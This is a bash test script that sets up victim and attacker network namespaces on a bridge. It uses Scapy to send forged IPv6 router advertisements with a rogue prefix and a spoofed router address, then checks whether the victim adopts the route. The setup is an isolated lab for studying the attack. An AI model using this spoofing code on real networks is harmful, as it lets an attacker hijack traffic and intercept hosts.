#!/usr/bin/env bash
# Debug: does a plain rogue RA reach the victim and get installed? (step-1 isolation)
set -u
BR=brlab; VNS=victim; ANS=attacker
VV=v-vic; VA=v-att; PV=p-vic; PA=p-att
cleanup(){ ip netns del $VNS 2>/dev/null; ip netns del $ANS 2>/dev/null; ip link del $BR 2>/dev/null; }
trap cleanup EXIT; cleanup

ip link add $BR type bridge; ip link set $BR up
ip netns add $VNS; ip netns add $ANS
ip link add $VV type veth peer name $PV; ip link add $VA type veth peer name $PA
ip link set $PV netns $VNS; ip link set $PA netns $ANS
ip link set $VV master $BR up; ip link set $VA master $BR up
ip netns exec $VNS ip link set lo up; ip netns exec $VNS ip link set $PV up
ip netns exec $ANS ip link set lo up; ip netns exec $ANS ip link set $PA up

ip netns exec $VNS sysctl -qw net.ipv6.conf.all.disable_ipv6=0
ip netns exec $VNS sysctl -qw net.ipv6.conf.all.forwarding=0
ip netns exec $VNS sysctl -qw "net.ipv6.conf.$PV.disable_ipv6=0"
ip netns exec $VNS sysctl -qw "net.ipv6.conf.$PV.accept_ra=2"
ip netns exec $VNS sysctl -qw "net.ipv6.conf.$PV.accept_ra_defrtr=1"
ip netns exec $VNS sysctl -qw "net.ipv6.conf.$PV.autoconf=1"
sleep 2

echo "== victim sysctls =="
ip netns exec $VNS sysctl net.ipv6.conf.$PV.accept_ra net.ipv6.conf.$PV.disable_ipv6 net.ipv6.conf.$PV.forwarding 2>&1
echo "== victim link-local (before) =="; ip netns exec $VNS ip -6 addr show dev $PV
echo "== pre route =="; ip netns exec $VNS ip -6 route

ip netns exec $VNS timeout 8 tcpdump -i $PV -n icmp6 -w /root/vic.pcap 2>/dev/null &
sleep 1

ip netns exec $ANS python3 - "$PA" <<'PY'
import sys
from scapy.all import *
conf.verb=0
iface=sys.argv[1]; ll=get_if_hwaddr(iface)
ra=(IPv6(src="fe80::babe",dst="ff02::1")/
    ICMPv6ND_RA(routerlifetime=1800)/
    ICMPv6NDOptPrefixInfo(prefix="fd00:dead:beef::",prefixlen=64,L=1,A=1,
                          validlifetime=3600,preferredlifetime=1800)/
    ICMPv6NDOptSrcLLAddr(lladdr=ll))
sendp(Ether(src=ll,dst="33:33:00:00:00:01")/ra, iface=iface, count=3, inter=0.3, verbose=0)
print("sent 3 RAs, src_mac",ll,"src_ip fe80::babe prefix fd00:dead:beef::/64")
PY

sleep 3
echo "== RAs seen at victim (pcap) =="; tcpdump -nr /root/vic.pcap 2>/dev/null | head
echo "== post addr =="; ip netns exec $VNS ip -6 addr show dev $PV
echo "== post route =="; ip netns exec $VNS ip -6 route
